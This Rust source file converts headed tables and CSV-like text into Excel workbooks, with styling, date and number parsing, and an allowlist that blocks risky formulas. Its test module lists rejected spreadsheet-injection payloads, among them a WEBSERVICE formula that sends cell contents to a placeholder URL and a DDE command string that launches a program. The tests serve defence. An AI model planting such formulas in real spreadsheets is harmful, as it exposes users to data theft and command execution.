//! Excel workbooks: a sheet for each heading that has a table below it.

use crate::text::{plain, Block, Line};
use crate::{content_types, core, from_right, pack, relations, safe, RELATIONS};
use anyhow::{ensure, Result};

const MAIN: &str = "http://schemas.openxmlformats.org/spreadsheetml/2006/main";

/// Functions that only calculate. Others could send what is in the sheet to the
/// internet, or read other files, and the text may come from a web page.
const FUNCTIONS: [&str; 62] = [
    "SUM",
    "AVERAGE",
    "MIN",
    "MAX",
    "COUNT",
    "COUNTA",
    "COUNTBLANK",
    "COUNTIF",
    "COUNTIFS",
    "SUMIF",
    "SUMIFS",
    "AVERAGEIF",
    "AVERAGEIFS",
    "IF",
    "IFERROR",
    "AND",
    "OR",
    "NOT",
    "ROUND",
    "ROUNDUP",
    "ROUNDDOWN",
    "ABS",
    "SQRT",
    "POWER",
    "MOD",
    "INT",
    "MEDIAN",
    "MODE",
    "STDEV",
    "VAR",
    "LARGE",
    "SMALL",
    "RANK",
    "PRODUCT",
    "SUMPRODUCT",
    "VLOOKUP",
    "HLOOKUP",
    "INDEX",
    "MATCH",
    "TODAY",
    "NOW",
    "DATE",
    "YEAR",
    "MONTH",
    "DAY",
    "WEEKDAY",
    "DAYS",
    "EDATE",
    "EOMONTH",
    "CONCATENATE",
    "LEFT",
    "RIGHT",
    "MID",
    "LEN",
    "TRIM",
    "UPPER",
    "LOWER",
    "TEXT",
    "PMT",
    "FV",
    "PV",
    "RATE",
];

/// The looks of a cell, by their place in the list of styles below.
#[derive(Clone, Copy)]
enum Look {
    Usual = 0,
    Head = 1,
    Whole = 2,
    Decimal = 3,
    Percent = 4,
    Date = 5,
    Dollar = 6,
    Euro = 7,
    Pound = 8,
    Title = 9,
}

enum Value {
    Text(String),
    Number(f64),
    Formula(String),
}

struct Sheet {
    name: String,
    /// Tables one below the other, with an empty row in between.
    rows: Vec<Vec<(Value, Look)>>,
    /// The size of the only table, for its filter.
    table: Option<(usize, usize)>,
}

pub fn make(title: &str, blocks: &[Block]) -> Result<Vec<u8>> {
    let sheets = sheets(title, blocks);
    ensure!(!sheets.is_empty(), "a workbook needs a table");
    let mut parts = Vec::new();
    let mut kinds = vec![
        ("xl/workbook.xml".to_owned(), "spreadsheetml.sheet.main"),
        ("xl/styles.xml".to_owned(), "spreadsheetml.styles"),
    ];
    let (mut list, mut targets, mut names) = (String::new(), Vec::new(), String::new());
    for (n, sheet) in sheets.iter().enumerate() {
        let file = format!("worksheets/sheet{}.xml", n + 1);
        list += &format!(
            "<sheet name=\"{}\" sheetId=\"{}\" r:id=\"rId{1}\"/>",
            safe(&sheet.name),
            n + 1
        );
        if let Some((rows, columns)) = sheet.table {
            names += &format!(
                "<definedName name=\"_xlnm._FilterDatabase\" localSheetId=\"{n}\" hidden=\"1\">'{}'!$A$1:${}${rows}</definedName>",
                safe(&sheet.name.replace('\'', "''")),
                column(columns - 1)
            );
        }
        parts.push((format!("xl/{file}"), sheet.xml(n == 0)));
        kinds.push((format!("xl/{file}"), "spreadsheetml.worksheet"));
        targets.push(file);
    }
    let mut related: Vec<_> = targets.iter().map(|t| ("worksheet", t.as_str())).collect();
    related.push(("styles", "styles.xml"));
    let names = match names.is_empty() {
        true => names,
        false => format!("<definedNames>{names}</definedNames>"),
    };
    let workbook = format!(
        "<workbook xmlns=\"{MAIN}\" xmlns:r=\"{RELATIONS}\"><sheets>{list}</sheets>{names}<calcPr calcId=\"191029\" fullCalcOnLoad=\"1\"/></workbook>"
    );
    let part = |name: &str, xml: String| (name.to_owned(), xml);
    parts.insert(0, part("[Content_Types].xml", content_types(&kinds)));
    parts.extend([
        part(
            "_rels/.rels",
            relations(&[
                ("officeDocument", "xl/workbook.xml"),
                ("core", "docProps/core.xml"),
            ]),
        ),
        part("docProps/core.xml", core(title)),
        part("xl/workbook.xml", workbook),
        part("xl/_rels/workbook.xml.rels", relations(&related)),
        part("xl/styles.xml", styles()),
    ]);
    pack(&parts)
}

fn sheets(title: &str, blocks: &[Block]) -> Vec<Sheet> {
    let mut all: Vec<Sheet> = Vec::new();
    let mut name = String::new();
    // Nothing but text above a table would push the rows down that its
    // formulas count on, so it goes below.
    let mut words: Vec<String> = Vec::new();
    let mut fresh = true;
    let put_words = |all: &mut Vec<Sheet>, words: &mut Vec<String>| {
        if let Some(sheet) = all.last_mut().filter(|_| !words.is_empty()) {
            sheet.rows.push(Vec::new());
            sheet
                .rows
                .extend(words.drain(..).map(|w| vec![(Value::Text(w), Look::Usual)]));
        }
    };
    for block in blocks {
        let table = match block {
            Block::Heading(_, line) => {
                if !fresh {
                    put_words(&mut all, &mut words);
                }
                name = plain(line);
                fresh = true;
                continue;
            }
            Block::Table(rows) => rows.clone(),
            Block::Text(line) => {
                let text = plain(line);
                match separated(&text) {
                    Some(rows) => rows,
                    None => {
                        words.push(text);
                        continue;
                    }
                }
            }
            Block::Item(_, _, line) | Block::Quote(line) => {
                words.push(plain(line));
                continue;
            }
            Block::Code(text) => match separated(text) {
                Some(rows) => rows,
                None => {
                    words.push(text.clone());
                    continue;
                }
            },
            Block::Rule => continue,
        };
        let size = (table.len(), table[0].len());
        let rows = table.iter().enumerate().map(|(n, row)| {
            let cells = row.iter().map(|cell| match n {
                0 => (Value::Text(plain(cell)), Look::Head),
                _ => understand(&plain(cell)),
            });
            cells.collect()
        });
        match all.last_mut().filter(|_| !fresh) {
            Some(sheet) => {
                sheet.rows.push(Vec::new());
                sheet.rows.extend(rows);
                sheet.table = None;
            }
            None => {
                let wanted = if name.is_empty() { title } else { &name };
                let name = free(wanted, &all);
                all.push(Sheet {
                    name,
                    rows: rows.collect(),
                    table: Some(size),
                });
            }
        }
        fresh = false;
    }
    put_words(&mut all, &mut words);
    all
}

/// Lines with commas, semicolons or tabs, as in a CSV file.
fn separated(text: &str) -> Option<Vec<Vec<Line>>> {
    let lines: Vec<_> = text.lines().filter(|l| !l.trim().is_empty()).collect();
    let first = lines.first()?;
    let sign = ['\t', ';', ','].into_iter().find(|s| first.contains(*s))?;
    let rows: Vec<Vec<String>> = lines.iter().map(|l| split(l, sign)).collect();
    let width = rows[0].len();
    if rows.len() < 2 || rows.iter().any(|r| r.len() != width) {
        return None;
    }
    let cell = |text: String| {
        vec![crate::text::Run {
            text,
            ..Default::default()
        }]
    };
    Some(
        rows.into_iter()
            .map(|row| row.into_iter().map(cell).collect())
            .collect(),
    )
}

fn split(line: &str, sign: char) -> Vec<String> {
    let mut all = vec![String::new()];
    let mut quoted = false;
    for c in line.chars() {
        match c {
            '"' => quoted = !quoted,
            c if c == sign && !quoted => all.push(String::new()),
            c => all.last_mut().unwrap().push(c),
        }
    }
    all.iter().map(|cell| cell.trim().to_owned()).collect()
}

/// Excel allows 31 letters, and some signs not at all.
fn free(wanted: &str, all: &[Sheet]) -> String {
    let clean: String = wanted
        .chars()
        .filter(|c| !"[]:*?/\\".contains(*c) && !c.is_control())
        .collect();
    let clean = clean.trim().trim_matches('\'').trim();
    let clean = if clean.is_empty() { "Sheet" } else { clean };
    let taken = |name: &str| {
        all.iter()
            .any(|s| s.name.to_lowercase() == name.to_lowercase())
    };
    let name: String = clean.chars().take(31).collect();
    let more = (2..).map(|n| {
        let short: String = clean.chars().take(27).collect();
        format!("{short} {n}")
    });
    std::iter::once(name)
        .chain(more)
        .find(|name| !taken(name))
        .unwrap_or_default()
}

/// Numbers, money, dates and formulas become what they mean.
fn understand(text: &str) -> (Value, Look) {
    let text = text.trim();
    if let Some(formula) = text.strip_prefix('=') {
        if is_harmless(formula) {
            return (Value::Formula(formula.trim().into()), Look::Usual);
        }
        return (Value::Text(text.into()), Look::Usual);
    }
    if let Some(day) = day(text) {
        return (Value::Number(day), Look::Date);
    }
    let (rest, minus) = match text.strip_prefix(['-', '−']) {
        Some(rest) => (rest.trim(), true),
        None => (text, false),
    };
    let money = [('$', Look::Dollar), ('€', Look::Euro), ('£', Look::Pound)];
    let found = money.into_iter().find_map(|(sign, look)| {
        let rest = rest
            .strip_prefix(sign)
            .or_else(|| rest.strip_suffix(sign))?;
        Some((rest.trim(), look))
    });
    let (digits, look) = match (found, rest.strip_suffix('%')) {
        (Some((digits, look)), _) => (digits, Some(look)),
        (None, Some(digits)) => (digits.trim(), Some(Look::Percent)),
        _ => (rest, None),
    };
    let Some(mut number) = number(digits) else {
        return (Value::Text(text.into()), Look::Usual);
    };
    if minus {
        number = -number;
    }
    if matches!(look, Some(Look::Percent)) {
        // So that 20% is not 0.20000000000000001.
        number = (number * 1e8).round() / 1e10;
    }
    let usual = match digits.contains(',') {
        false => Look::Usual,
        true if digits.contains('.') => Look::Decimal,
        true => Look::Whole,
    };
    (Value::Number(number), look.unwrap_or(usual))
}

/// "1,250.5", but not "007", a phone number or a version.
fn number(text: &str) -> Option<f64> {
    let (whole, part) = text.split_once('.').unwrap_or((text, ""));
    let digits = |s: &str| s.chars().all(|c| c.is_ascii_digit());
    let mut groups = whole.split(',');
    let first = groups.next()?;
    let groups: Vec<_> = groups.collect();
    let good = !first.is_empty()
        && digits(first)
        && digits(part)
        && !text.ends_with('.')
        && (first == "0" || !first.starts_with('0'))
        && groups.iter().all(|g| g.len() == 3 && digits(g))
        && (groups.is_empty() || first.len() <= 3)
        // Excel keeps 15 digits, and longer numbers are not for counting.
        && whole.len() + part.len() <= 15;
    good.then(|| text.replace(',', "").parse().ok()).flatten()
}

/// "2026-03-14", as the days since 1900 that Excel counts.
fn day(text: &str) -> Option<f64> {
    let parts: Vec<_> = text.split('-').collect();
    let [y, m, d] = parts[..] else { return None };
    if (y.len(), m.len(), d.len()) != (4, 2, 2) {
        return None;
    }
    let (y, m, d): (i64, i64, i64) = (y.parse().ok()?, m.parse().ok()?, d.parse().ok()?);
    if !(1901..=2200).contains(&y) || !(1..=12).contains(&m) || !(1..=31).contains(&d) {
        return None;
    }
    // Howard Hinnant's count of days, from 1970.
    let y = if m <= 2 { y - 1 } else { y };
    let (era, month) = (y / 400, (m + 9) % 12);
    let in_era = y - era * 400;
    let days = era * 146_097 + in_era * 365 + in_era / 4 - in_era / 100 + (153 * month + 2) / 5 + d
        - 1
        - 719_468;
    Some((days + 25_569) as f64)
}

fn is_harmless(formula: &str) -> bool {
    // Text in quotes can be anything.
    let mut outside = String::new();
    for (n, part) in formula.split('"').enumerate() {
        if n % 2 == 0 {
            outside += part;
        }
    }
    let fits = |c: char| c.is_ascii_alphanumeric() || " +-*/^&=<>(),.:$%_!'".contains(c);
    if formula.trim().is_empty()
        || formula.matches('"').count() % 2 == 1
        || !outside.chars().all(fits)
    {
        return false;
    }
    if outside.matches('(').count() != outside.matches(')').count() {
        return false;
    }
    let mut calls = outside.split('(').collect::<Vec<_>>();
    calls.pop();
    calls.iter().all(|before| {
        let name = before
            .rsplit(|c: char| !c.is_ascii_alphanumeric() && c != '.' && c != '_')
            .next();
        let name = name.unwrap_or_default().to_uppercase();
        // Nothing before it is a bracket of its own.
        name.is_empty() || FUNCTIONS.contains(&name.as_str())
    })
}

fn column(n: usize) -> String {
    let letter = char::from(b'A' + (n % 26) as u8);
    match n / 26 {
        0 => letter.into(),
        more => format!("{}{letter}", column(more - 1)),
    }
}

impl Sheet {
    fn xml(&self, first: bool) -> String {
        let columns = self.rows.iter().map(Vec::len).max().unwrap_or(1);
        let mut widths = vec![9_usize; columns];
        let mut all = String::new();
        let mut rows = String::new();
        for (r, row) in self.rows.iter().enumerate() {
            if row.is_empty() {
                continue;
            }
            rows += &format!("<row r=\"{}\">", r + 1);
            for (c, (value, look)) in row.iter().enumerate() {
                let (at, style) = (format!("{}{}", column(c), r + 1), *look as usize);
                let length = match value {
                    Value::Text(text) if text.is_empty() => continue,
                    Value::Text(text) => {
                        all += text;
                        rows += &format!("<c r=\"{at}\" s=\"{style}\" t=\"inlineStr\"><is><t xml:space=\"preserve\">{}</t></is></c>", safe(text));
                        // A single cell in a row is a remark, which may run over.
                        if row.len() == 1 && columns > 1 {
                            0
                        } else {
                            text.chars().count()
                        }
                    }
                    Value::Number(number) => {
                        rows += &format!("<c r=\"{at}\" s=\"{style}\"><v>{number}</v></c>");
                        number.to_string().len() + 3
                    }
                    Value::Formula(formula) => {
                        rows +=
                            &format!("<c r=\"{at}\" s=\"{style}\"><f>{}</f></c>", safe(formula));
                        10
                    }
                };
                // The names of columns have a button beside them.
                let length = length + if matches!(look, Look::Head) { 5 } else { 2 };
                widths[c] = widths[c].max(length.min(60));
            }
            rows += "</row>";
        }
        let widths: String = widths
            .iter()
            .enumerate()
            .map(|(n, w)| {
                format!(
                    "<col min=\"{0}\" max=\"{0}\" width=\"{w}\" customWidth=\"1\"/>",
                    n + 1
                )
            })
            .collect();
        let right = if from_right(&all) {
            " rightToLeft=\"1\""
        } else {
            ""
        };
        let shown = if first { " tabSelected=\"1\"" } else { "" };
        let filter = self.table.map_or(String::new(), |(rows, columns)| {
            format!("<autoFilter ref=\"A1:{}{rows}\"/>", column(columns - 1))
        });
        format!(
            "<worksheet xmlns=\"{MAIN}\"><sheetViews><sheetView{right}{shown} workbookViewId=\"0\">\
<pane ySplit=\"1\" topLeftCell=\"A2\" activePane=\"bottomLeft\" state=\"frozen\"/></sheetView></sheetViews>\
<cols>{widths}</cols><sheetData>{rows}</sheetData>{filter}</worksheet>"
        )
    }
}

fn styles() -> String {
    let formats = [
        (164, "yyyy\\-mm\\-dd"),
        (165, "[$$-409]#,##0.00"),
        (166, "#,##0.00\\ [$€-1]"),
        (167, "[$£-809]#,##0.00"),
    ];
    let formats: String = formats
        .iter()
        .map(|(n, code)| format!("<numFmt numFmtId=\"{n}\" formatCode=\"{}\"/>", safe(code)))
        .collect();
    // In the order of `Look`: number, font, fill, border.
    let looks = [
        (0, 0, 0, 0),
        (0, 1, 2, 1),
        (3, 0, 0, 0),
        (4, 0, 0, 0),
        (9, 0, 0, 0),
        (164, 0, 0, 0),
        (165, 0, 0, 0),
        (166, 0, 0, 0),
        (167, 0, 0, 0),
        (0, 1, 0, 0),
    ];
    debug_assert_eq!(looks.len(), Look::Title as usize + 1);
    let looks: String = looks
        .iter()
        .map(|(number, font, fill, border)| {
            format!("<xf numFmtId=\"{number}\" fontId=\"{font}\" fillId=\"{fill}\" borderId=\"{border}\" xfId=\"0\" applyNumberFormat=\"1\" applyFont=\"1\" applyFill=\"1\" applyBorder=\"1\"/>")
        })
        .collect();
    format!(
        "<styleSheet xmlns=\"{MAIN}\"><numFmts count=\"4\">{formats}</numFmts>\
<fonts count=\"2\"><font><sz val=\"11\"/><name val=\"Calibri\"/></font><font><b/><sz val=\"11\"/><name val=\"Calibri\"/></font></fonts>\
<fills count=\"3\"><fill><patternFill patternType=\"none\"/></fill><fill><patternFill patternType=\"gray125\"/></fill>\
<fill><patternFill patternType=\"solid\"><fgColor rgb=\"FFFFF2B3\"/></patternFill></fill></fills>\
<borders count=\"2\"><border><left/><right/><top/><bottom/><diagonal/></border>\
<border><left/><right/><top/><bottom style=\"medium\"><color rgb=\"FFF9C106\"/></bottom><diagonal/></border></borders>\
<cellStyleXfs count=\"1\"><xf numFmtId=\"0\" fontId=\"0\" fillId=\"0\" borderId=\"0\"/></cellStyleXfs>\
<cellXfs count=\"10\">{looks}</cellXfs></styleSheet>"
    )
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn cells_are_what_they_mean() {
        let number = |text: &str| match understand(text) {
            (Value::Number(n), look) => Some((n, look as usize)),
            _ => None,
        };
        assert_eq!(number("1,250.5"), Some((1250.5, 3)));
        assert_eq!(number("20%"), Some((0.2, 4)));
        assert_eq!(number("-$3.50"), Some((-3.5, 6)));
        assert_eq!(number("12 €"), Some((12.0, 7)));
        assert_eq!(number("2026-03-14"), Some((46095.0, 5)));
        for text in [
            "007",
            "1,25",
            "1.2.3",
            "+49 30 1234",
            "12345678901234567",
            "",
            "5.",
            "3 m",
            "2026-13-01",
        ] {
            assert!(number(text).is_none(), "{text}");
        }
    }

    #[test]
    fn formulas_only_calculate() {
        for good in [
            "SUM(B2:B9)",
            "B2*1.19",
            "IF(A2>3,\"yes, it's [big]\",\"no\")",
            "(A1+A2)/2",
            "'My sheet'!B2",
            "round(sum(A1:A3), 2)",
        ] {
            assert!(is_harmless(good), "{good}");
        }
        for bad in [
            "WEBSERVICE(\"http://a.b/\"&A1)",
            "HYPERLINK(\"http://a\",\"x\")",
            "cmd|' /C calc'!A0",
            "[other.xlsx]Sheet1!A1",
            "SUM(A1",
            "INDIRECT(\"A1\")",
            "",
            "IF(1,WEBSERVICE(\"x\"))",
            "\"open",
        ] {
            assert!(!is_harmless(bad), "{bad}");
        }
    }

    #[test]
    fn each_heading_gets_a_sheet() {
        let text = "# Budget\n\nFor May.\n\n| A | B |\n|---|---|\n| x | 1 |\n\n## Costs: May/June\n\nName,Price\nTea,\"1,200\"\n\n## Costs: May/June\n| C |\n|---|\n| 1 |";
        let all = sheets("File", &crate::text::read(text));
        let names: Vec<_> = all.iter().map(|s| s.name.as_str()).collect();
        assert_eq!(names, ["Budget", "Costs MayJune", "Costs MayJune 2"]);
        assert!(matches!(&all[0].rows[3][0].0, Value::Text(t) if t == "For May."));
        assert!(matches!(all[1].rows[1][1], (Value::Number(n), _) if n == 1200.0));
        assert_eq!(
            (column(0), column(25), column(26), column(701)),
            ("A".into(), "Z".into(), "AA".into(), "ZZ".into())
        );
        assert!(make("x", &crate::text::read("Only words")).is_err());
    }
}
